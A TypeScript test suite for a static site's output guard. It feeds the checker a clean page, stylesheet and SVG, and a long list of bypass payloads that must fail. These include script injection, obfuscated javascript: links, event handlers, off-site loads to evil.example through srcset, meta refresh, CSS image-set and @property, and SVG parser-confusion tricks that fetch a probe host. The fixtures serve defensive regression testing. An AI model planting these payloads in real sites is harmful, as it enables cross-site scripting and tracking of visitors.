// The built-site guard (P0-30): a clean page and stylesheet pass, and every bypass found in the
// security reviews of PR #82 fails. Each payload is a fixture here, so a regression fails CI.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import {
  checkBytes,
  checkFile,
  checkPage,
  checkStylesheet,
  checkSvg,
  linkedStylesheets,
  stripBase,
  SECURITY_LINK,
} from '../src/lib/dist-check.ts';

const required = {
  disclaimer: 'This material teaches software design.',
  trademark: 'Product names are trademarks of their owners. Inclusion is not endorsement.',
};

const HEAD =
  '<meta charset="utf-8"><title>T</title><link rel="icon" href="/favicon.ico" sizes="48x48">' +
  '<link rel="apple-touch-icon" href="/apple-touch-icon.png"><link rel="manifest" href="/site.webmanifest">' +
  '<script src="/_astro/theme-init.js"></script><link rel="stylesheet" href="/_astro/site.css">';
const FOOTER =
  `<footer><aside data-disclaimer><p>${required.disclaimer}</p></aside>` +
  `<p data-trademark>${required.trademark}</p>` +
  `<a href="${SECURITY_LINK}">Security policy</a><a href="https://github.com/x">Source</a></footer>`;

function page(head = '', body = '', footer = FOOTER): string {
  return (
    `<!DOCTYPE html><html lang="en"><head>${HEAD}${head}</head><body>` +
    `<a class="skip-link" href="#main">Skip</a><main id="main">${body}<a href="../b1/">B1</a></main>` +
    `${footer}<script type="module" src="/_astro/switch.js"></script></body></html>`
  );
}

void test('a clean page passes', () => {
  assert.deepEqual(checkPage(page(), required, 'en/index.html'), []);
});

void test('the root redirect form the shell emits passes', () => {
  const refresh = '<meta http-equiv="refresh" content="0; url=/en/">';
  assert.deepEqual(checkPage(page(refresh), required, 'index.html'), []);
});

// [name, head HTML, body HTML]. Each must produce at least one problem.
const PAYLOADS: [string, string, string][] = [
  ['unquoted external script src', '<script src=https://evil.example/x.js></script>', ''],
  ['single-quoted external script src', "<script src='//evil.example/x.js'></script>", ''],
  ['inline script', '<script>alert(1)</script>', ''],
  ['data: script', '<script src="data:text/javascript,alert(1)"></script>', ''],
  ['script with src and inline content', '<script src="/a.js">alert(1)</script>', ''],
  [
    'img srcset later candidate',
    '',
    '<img src="/a.png" srcset="/a.png 1x, https://evil.example/b.png 2x">',
  ],
  [
    'source srcset later candidate',
    '',
    '<picture><source srcset="/a.png 1x, https://evil.example/b.png 2x"></picture>',
  ],
  ['unquoted preload', '<link rel=preload href=https://evil.example/f.woff2>', ''],
  [
    'fake canonical through title',
    '<link rel="stylesheet" title=\' rel="canonical"\' href="https://evil.example/a.css">',
    '',
  ],
  ['external canonical', '<link rel="canonical" href="https://evil.example/">', ''],
  ['external manifest', '<link rel="manifest" href="https://evil.example/m.webmanifest">', ''],
  ['external touch icon', '<link rel="apple-touch-icon" href="//evil.example/i.png">', ''],
  ['style element with solidus', '<style/>p{color:red}</style>', ''],
  ['style element', '<style>p{}</style>', ''],
  ['style attribute with solidus', '', '<p/style="color:red">x</p>'],
  ['style attribute', '', '<p style="color:red">x</p>'],
  ['event handler with solidus', '', '<img/src="/x"/onerror=alert(1)>'],
  ['event handler', '', '<div onclick="x()">x</div>'],
  ['SVG image href', '', '<svg><image href="https://evil.example/i.png"></image></svg>'],
  ['SVG use href', '', '<svg><use href="https://evil.example/s.svg#a"></use></svg>'],
  ['SVG use xlink:href', '', '<svg><use xlink:href="https://evil.example/s.svg#a"></use></svg>'],
  ['video poster', '', '<video poster="https://evil.example/p.png"></video>'],
  ['input type=image', '', '<input type=image src="https://evil.example/i.png">'],
  ['unquoted object data', '', '<object data=https://evil.example/o></object>'],
  ['base href', '<base href="https://evil.example/">', ''],
  [
    'external meta refresh',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
    '',
  ],
  [
    'quoted external meta refresh',
    '<meta http-equiv="refresh" content="0; URL=\'//evil.example/\'">',
    '',
  ],
  [
    'fractional-delay meta refresh',
    '<meta http-equiv="refresh" content=".5;url=https://evil.example/">',
    '',
  ],
  [
    'malformed-delay meta refresh',
    '<meta http-equiv="refresh" content="0.5.5;url=https://evil.example/">',
    '',
  ],
  [
    'open-quote meta refresh',
    '<meta http-equiv="refresh" content="0; url=\'https://evil.example/">',
    '',
  ],
  [
    'quote-cut-short meta refresh',
    '<meta http-equiv="refresh" content="0; url=\'/en/\'x;url=//evil.example/">',
    '',
  ],
  [
    'double-quoted meta refresh with trailing junk',
    '<meta http-equiv="refresh" content="0;url=&quot;https://evil.example/&quot;junk">',
    '',
  ],
  [
    'comma-separated meta refresh',
    '<meta http-equiv="refresh" content="0, url=//evil.example">',
    '',
  ],
  ['meta refresh without url=', '<meta http-equiv="refresh" content="0;https://evil.example">', ''],
  [
    'iframe srcdoc with encoded script',
    '',
    '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
  ],
  ['entity-encoded javascript: link', '', '<a href="&#106;avascript:alert(1)">x</a>'],
  ['javascript: link with tab', '', '<a href="java&#9;script:alert(1)">x</a>'],
  ['data: link', '', '<a href="data:text/html,x">x</a>'],
  ['form action off-site', '', '<form action="https://evil.example/"><input name="a"></form>'],
  ['template element', '', '<template><img src="https://evil.example/x"></template>'],
  ['unknown attribute', '', '<div foo="bar">x</div>'],
];

for (const [name, head, body] of PAYLOADS) {
  void test(`the guard catches: ${name}`, () => {
    const problems = checkPage(page(head, body), required, 'en/index.html');
    assert.ok(problems.length > 0, `no problem reported for ${name}`);
  });
}

void test('the seed control of a lesson page passes, and a formaction on it does not (P1-23)', () => {
  const control =
    '<form data-seed-control><label for="s">Seed</label><input id="s" type="text" inputmode="numeric" autocomplete="off" spellcheck="false" maxlength="20" disabled><button type="submit" disabled>Re-run</button></form>';
  assert.deepEqual(checkPage(page('', control), required, 'en/index.html'), []);
  const hijack = control.replace(
    'type="submit"',
    'type="submit" formaction="https://evil.example/"',
  );
  assert.ok(checkPage(page('', hijack), required, 'en/index.html').length > 0);
});

void test('the required footer items must be real elements, not comments', () => {
  const commented = `<!-- <aside data-disclaimer>${required.disclaimer}</aside> <p data-trademark>${required.trademark}</p> <a href="${SECURITY_LINK}">Security policy</a> -->`;
  const problems = checkPage(page('', '', commented), required, 'en/index.html');
  assert.ok(problems.includes('does not carry the disclaimer'));
  assert.ok(problems.includes('does not carry the trademark line'));
  assert.ok(problems.includes('has no link to SECURITY.md'));
});

void test('the required items fail when missing, and in the wrong element', () => {
  const plain = `<p>${required.disclaimer} ${required.trademark}</p>`;
  const problems = checkPage(page('', '', plain), required, 'en/index.html');
  assert.ok(problems.includes('does not carry the disclaimer'));
  assert.ok(problems.includes('does not carry the trademark line'));
  assert.ok(problems.includes('has no link to SECURITY.md'));
  const noSkip = page().replace('class="skip-link" ', '');
  assert.ok(checkPage(noSkip, required).includes('has no skip link'));
  const noLang = page().replace(' lang="en"', '');
  assert.ok(checkPage(noLang, required).includes('has no lang on <html>'));
});

void test('the token stylesheets and quoted font names pass', () => {
  const tokens = readFileSync(new URL('../../tokens/src/tokens.css', import.meta.url), 'utf8');
  const motion = readFileSync(new URL('../../tokens/src/motion.css', import.meta.url), 'utf8');
  assert.deepEqual(checkStylesheet(tokens), []);
  assert.deepEqual(checkStylesheet(motion), []);
});

void test('a clean stylesheet passes', () => {
  assert.deepEqual(checkStylesheet('a{color:var(--x)} b{background:url(/_astro/a.png)}'), []);
  assert.deepEqual(checkStylesheet('b{background:url(a.png)}', '_astro/site.css'), []);
});

const CSS_PAYLOADS: [string, string][] = [
  ['@import off-site', '@import url("https://evil.example/font.css"); a{color:red}'],
  ['@import on-site', "@import 'other.css'; a{color:red}"],
  ['background url off-site', 'a{background:url(https://evil.example/t.png)}'],
  ['protocol-relative url', 'a{background:url(//evil.example/t.png)}'],
  ['escaped url function', 'a{background:u\\72l(https://evil.example/t.png)}'],
  ['image-set string', 'a{background-image:image-set("https://evil.example/i.png" 1x)}'],
  ['font-face src', '@font-face{font-family:x;src:url(https://evil.example/f.woff2)}'],
  ['data: url', 'a{mask:url(data:image/svg+xml,abc)}'],
  [
    'image-set through a custom property',
    ':root{--x:"https://evil.example/x.png"} a{background-image:image-set(var(--x) 1x)}',
  ],
  [
    '-webkit-image-set through a custom property',
    ':root{--x:"https://evil.example/x.png"} a{background-image:-webkit-image-set(var(--x) 1x)}',
  ],
  [
    'cursor image-set through a custom property',
    ':root{--x:"https://evil.example/x.png"} a{cursor:image-set(var(--x) 1x),auto}',
  ],
  [
    'image-set with var() alone',
    ':root{--x:url(/a.png)} a{background-image:image-set(var(--x) 1x)}',
  ],
  ['data: string in a custom property', ':root{--x:"data:image/png;base64,AA"}'],
  // N3: a universal-syntax @property keeps initial-value as tokens the visitors never see.
  [
    '@property initial-value with image-set',
    '@property --probe-a { syntax: \'*\'; inherits: false; initial-value: image-set("http://127.0.0.1:8002/prop-imageset.png" 1x); } .site-footer { background-image: var(--probe-a); }',
  ],
  [
    '@property initial-value with -webkit-image-set',
    '@property --probe-b { syntax: \'*\'; inherits: false; initial-value: -webkit-image-set("http://127.0.0.1:8002/prop-webkit.png" 1x); } .site-header { background-image: var(--probe-b); }',
  ],
];

for (const [name, css] of CSS_PAYLOADS) {
  void test(`the stylesheet guard catches: ${name}`, () => {
    assert.ok(checkStylesheet(css).length > 0, `no problem reported for ${name}`);
  });
}

void test('srcset is split into candidates, and each candidate is checked', () => {
  const ok = '<img src="/a.png" srcset="/a.png 1x, /b.png 2x">';
  const later = '<img src="/a.png" srcset="/a.png 1x,https://evil.example/b.png 2x">';
  // img is not an allowed element, so compare the URL problems only.
  const urls = (html: string): string[] =>
    checkPage(page('', html), required, 'en/index.html').filter((p) => p.includes('loads'));
  assert.deepEqual(urls(ok), []);
  assert.equal(urls(later).length, 1);
  assert.match(urls(later)[0] ?? '', /evil\.example/);
});

void test('a data-disclaimer element whose text is only a comment does not count', () => {
  const footer = FOOTER.replace(`<p>${required.disclaimer}</p>`, `<!-- ${required.disclaimer} -->`);
  const problems = checkPage(page('', '', footer), required, 'en/index.html');
  assert.deepEqual(problems, ['does not carry the disclaimer']);
});

void test('linked stylesheets are listed by resolved path', () => {
  const html = page('<link rel="Stylesheet preload" href="../_astro/b.css">');
  assert.deepEqual(linkedStylesheets(html, 'en/index.html'), ['/_astro/site.css', '/_astro/b.css']);
});

void test('the site icons and manifest pass the file check', () => {
  for (const name of [
    'favicon.ico',
    'favicon-32x32.png',
    'apple-touch-icon.png',
    'icon-192.png',
    'icon-512.png',
    'icon-maskable-512.png',
    'site.webmanifest',
  ]) {
    const file = readFileSync(new URL(`../public/${name}`, import.meta.url));
    assert.deepEqual(checkFile(name, file), [], name);
  }
});

const SVG_PAYLOADS: [string, string][] = [
  ['script', '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'],
  ['event handler', '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>'],
  ['style element', '<svg xmlns="http://www.w3.org/2000/svg"><style>*{}</style></svg>'],
  [
    'foreignObject',
    '<svg xmlns="http://www.w3.org/2000/svg"><foreignObject></foreignObject></svg>',
  ],
  [
    'image href',
    '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/x"/></svg>',
  ],
  [
    'use xlink:href',
    '<svg xmlns="http://www.w3.org/2000/svg"><use xlink:href="https://evil.example/x#a"/></svg>',
  ],
  [
    'fill url()',
    '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://evil.example/x#g)"/></svg>',
  ],
  [
    'xml-stylesheet',
    '<?xml-stylesheet href="https://evil.example/a.css"?><svg xmlns="http://www.w3.org/2000/svg"></svg>',
  ],
  // N4: under HTML rules a <title> inside an SVG <title> or <desc> is an HTML title whose content
  // is raw text, while the XML parser a browser uses for .svg reads it as elements.
  [
    'title nested in title',
    `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32" width="32" height="32">
  <title><title><script>fetch('http://127.0.0.1:8002/svg-script-ran')</script>\`\` &lt;image href="http://127.0.0.1:8002/svg-image.png" width="1" height="1"/&gt; \`\`<style>@import url(http://127.0.0.1:8002/svg-style.css);</style></title></title>
  <rect x="1" y="1" width="30" height="30" rx="8" fill="#F4F6F8"/>
</svg>`,
  ],
  [
    'title nested in desc',
    `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32" width="32" height="32">
  <desc><title><script>fetch('http://127.0.0.1:8002/svg-script-ran')</script></title></desc>
  <rect x="1" y="1" width="30" height="30" rx="8" fill="#F4F6F8"/>
</svg>`,
  ],
];

void test('an SVG with an XML declaration and plain title text passes', () => {
  const svg =
    '<?xml version="1.0" encoding="UTF-8"?>\n<svg xmlns="http://www.w3.org/2000/svg"><title>A &amp; B</title><rect x="1"/></svg>';
  assert.deepEqual(checkSvg(svg), []);
});

for (const [name, svg] of SVG_PAYLOADS) {
  void test(`the SVG check catches: ${name}`, () => {
    assert.ok(checkSvg(svg).length > 0, `no problem reported for ${name}`);
  });
}

// #88: the bytes of every file, and one fixture per SVG XML rule.
const bytes = (...b: number[]): Uint8Array => Uint8Array.from(b);
const utf16 = (text: string, bom: number[]): Uint8Array => {
  const out: number[] = [...bom];
  for (const ch of text) out.push(ch.charCodeAt(0), 0);
  return Uint8Array.from(out);
};

void test('plain UTF-8, with or without a UTF-8 BOM, passes the byte check', () => {
  assert.deepEqual(checkBytes(new TextEncoder().encode('<svg>\u00e9</svg>')), []);
  assert.deepEqual(checkBytes(bytes(0xef, 0xbb, 0xbf, 0x3c, 0x73)), []);
});

void test('a UTF-16 file with a byte-order mark fails the byte check', () => {
  const script = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>';
  for (const bom of [
    [0xff, 0xfe],
    [0xfe, 0xff],
  ]) {
    const problems = checkBytes(utf16(script, bom));
    assert.ok(
      problems.some((p) => p.includes('UTF-16 byte-order mark')),
      String(bom),
    );
  }
});

void test('a UTF-32 mark, a NUL byte and invalid UTF-8 fail the byte check', () => {
  assert.ok(checkBytes(bytes(0xff, 0xfe, 0, 0, 0x3c, 0, 0, 0)).some((p) => p.includes('UTF-32')));
  assert.ok(checkBytes(bytes(0x3c, 0x00, 0x73)).some((p) => p.includes('NUL')));
  assert.ok(checkBytes(bytes(0x3c, 0xc3, 0x28)).some((p) => p.includes('not valid UTF-8')));
  assert.ok(checkBytes(bytes(0xc0, 0xaf)).some((p) => p.includes('not valid UTF-8')));
});

const NS = 'xmlns="http://www.w3.org/2000/svg"';
// [rule, fixture, message that rule alone produces]. A fixture may also trip a rule the HTML parser
// ties to it (an element inside <desc> also leaves the SVG namespace); the message must be there.
const SVG_RULES: [string, string, string][] = [
  ['non-SVG-namespace element', `<svg ${NS}><p></p></svg>`, 'outside the SVG namespace'],
  ['raw "<" in title text', `<svg ${NS}><title>a &lt; b</title></svg>`, 'has text holding "<"'],
  ['element inside desc', `<svg ${NS}><desc><g></g></desc></svg>`, 'holds an element'],
  ['top-level text', `<svg ${NS}></svg>text`, 'has text outside the <svg> element'],
  ['missing xmlns', '<svg viewBox="0 0 1 1"></svg>', 'does not declare xmlns'],
  ['other xmlns', '<svg xmlns="http://www.w3.org/1999/xhtml"></svg>', 'does not declare xmlns'],
  ['text in a drawing element', `<svg ${NS}><g>hi</g></svg>`, 'only title and desc may hold'],
  ['comment', `<svg ${NS}><!-- x --></svg>`, 'comment, CDATA section'],
];
for (const [rule, svg, message] of SVG_RULES) {
  void test(`SVG rule: ${rule}`, () => {
    assert.ok(
      checkSvg(svg).some((p) => p.includes(message)),
      JSON.stringify(checkSvg(svg)),
    );
  });
}

void test('whitespace around the root and an XML declaration still pass', () => {
  assert.deepEqual(checkSvg(`<?xml version="1.0"?>\n<svg ${NS}>\n<title>a</title>\n</svg>\n`), []);
});

// #87: the base path is stripped on a "/" boundary only.
void test('stripBase strips the base path only at a / boundary', () => {
  assert.equal(stripBase('/sda/_astro/a.css', '/sda'), '/_astro/a.css');
  assert.equal(stripBase('/sdaevil/_astro/a.css', '/sda'), null);
  assert.equal(stripBase('/_astro/a.css', ''), '/_astro/a.css');
});

// Binary files pass by magic bytes; text files by UTF-8; any other kind fails.
void test('checkFile: binary kinds need their magic bytes, text kinds need UTF-8, others fail', () => {
  assert.deepEqual(checkFile('_astro/a.woff2', bytes(0x77, 0x4f, 0x46, 0x32, 0, 1, 0xff)), []);
  assert.deepEqual(checkFile('m/x.wasm', bytes(0x00, 0x61, 0x73, 0x6d, 1, 0, 0, 0)), []);
  assert.deepEqual(checkFile('i.png', bytes(0x89, 0x50, 0x4e, 0x47, 0xff, 0)), []);
  assert.deepEqual(checkFile('favicon.ico', bytes(0, 0, 1, 0, 0xff)), []);
  assert.ok(checkFile('a.woff2', bytes(1, 2, 3, 4)).length > 0, 'wrong magic');
  assert.ok(checkFile('a.wasm', new TextEncoder().encode('<script>')).length > 0);
  assert.ok(checkFile('a.exe', bytes(1, 2)).length > 0, 'unknown kind');
  assert.ok(checkFile('a', bytes(1, 2)).length > 0, 'no extension');
  assert.deepEqual(checkFile('_headers', new TextEncoder().encode('/\n  X: y\n')), []);
  for (const name of [
    'a.html',
    'a.css',
    'a.svg',
    'a.js',
    'a.mjs',
    'a.json',
    'a.txt',
    'a.webmanifest',
  ]) {
    assert.deepEqual(checkFile(name, new TextEncoder().encode('ok')), [], name);
    assert.ok(checkFile(name, bytes(0xff, 0xfe, 0x3c, 0)).length > 0, `${name} UTF-16`);
    assert.ok(checkFile(name, bytes(0x61, 0, 0x62)).length > 0, `${name} NUL`);
    assert.ok(checkFile(name, bytes(0xc0, 0xaf)).length > 0, `${name} invalid UTF-8`);
  }
});
